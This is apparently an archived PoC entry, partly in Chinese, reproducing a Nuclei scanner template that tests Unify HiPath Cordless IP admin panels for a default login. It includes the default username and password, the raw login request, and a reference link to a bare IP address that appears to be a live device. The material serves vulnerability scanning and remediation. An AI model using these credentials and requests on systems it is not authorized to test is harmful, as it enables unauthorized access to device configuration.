---
title: 'unify-hipath-default-login: Unify HiPath Cordless IP - Default Login'
cve: ''
severity: 高危
type: ''
vendor: unify
product: Unify HiPath Cordless IP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/unify/unify-hipath-default-login.yaml
biupoc_url: https://poc.biu.life/ti/BY38gxGnR4Adz2Xyum9KBzBl0N_zmGewPkXMYcIYNuQYRS-Q_QG_8pyjuB8nGlDAo8NbQqeHLjG4M_Q4lks9EMbwvqiU1Q7iLe9iUBkYUzaasQ
references:
- https://pentest-tools.com/vulnerabilities-exploits/unify-hipath-cordless-ip-default-login_26926
- https://s4e.io/tools/unify-hipath-cordless-ip-default-login-detection-scanner
- https://wiki.unify.com/images/d/dd/HiPath_Cordless_IP_V1,_Administrator_Documentation.pdf
- https://wiki.unify.com/images/4/4f/HiPath_Cordless_IP_V1_Service_Manual.pdf
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.6
- http://37.1.104.253:8080/
- https://wiki.unify.com/wiki/File:HiPath_Cordless_IP_V1R4_Admin_Handbuch_deu.pdf
---

# unify-hipath-default-login: Unify HiPath Cordless IP - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BY38gxGnR4Adz2Xyum9KBzBl0N_zmGewPkXMYcIYNuQYRS-Q_QG_8pyjuB8nGlDAo8NbQqeHLjG4M_Q4lks9EMbwvqiU1Q7iLe9iUBkYUzaasQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Unify HiPath Cordless IP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Default login credentials on the Unify HiPath Cordless IP admin center were discovered.

## PoC

```yaml
id: unify-hipath-default-login

info:
  name: Unify HiPath Cordless IP - Default Login
  author: FLX
  severity: high
  description: |
    Default login credentials on the Unify HiPath Cordless IP admin center were discovered.
  impact: |
    An attacker could gain unauthorized access to the admin center and potentially change the configuration of the devices configured on the service.
  remediation: |
    Change the default password to a strong password.
  reference:
    - https://wiki.unify.com/images/d/dd/HiPath_Cordless_IP_V1,_Administrator_Documentation.pdf
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:unify:hipath:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    product: hipath
    vendor: unify
  tags: default-login,unify,hipath,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: body
        words:
          - "/html/wbm_login.html"

  - raw:
      - |
        POST /cgi-bin/ikon_button.exe?page=1500&button=51&line=0&eventid=0&WbmSessionId=nosession&Username={{user}}&Password={{pass}}&CountryCode=en&NoSessionTimeout=false&SwitchLanguage=false HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      user:
        - Unify
      pass:
        - 1q21q2

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - "{\"success\":true"
          - "There is another user logged in"
        condition: or
# digest: 4a0a00473045022100cce3af363a958c1242e56cff19ac8af640db03f82564857d6f1a909a927c025e02201fab44f7d374e6d23baebce5703ce17f3bc2ee8a5fbcc297a19e6b517905b3b9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unify-hipath-default-login-unify-hipath-cordless-ip-default-login.yaml`](../../pocs/2025/2025_unify-hipath-default-login-unify-hipath-cordless-ip-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/unify/unify-hipath-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/unify-hipath-cordless-ip-default-login_26926
- https://s4e.io/tools/unify-hipath-cordless-ip-default-login-detection-scanner
- https://wiki.unify.com/images/d/dd/HiPath_Cordless_IP_V1,_Administrator_Documentation.pdf
- https://wiki.unify.com/images/4/4f/HiPath_Cordless_IP_V1_Service_Manual.pdf
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.6
- http://37.1.104.253:8080/
- https://wiki.unify.com/wiki/File:HiPath_Cordless_IP_V1R4_Admin_Handbuch_deu.pdf
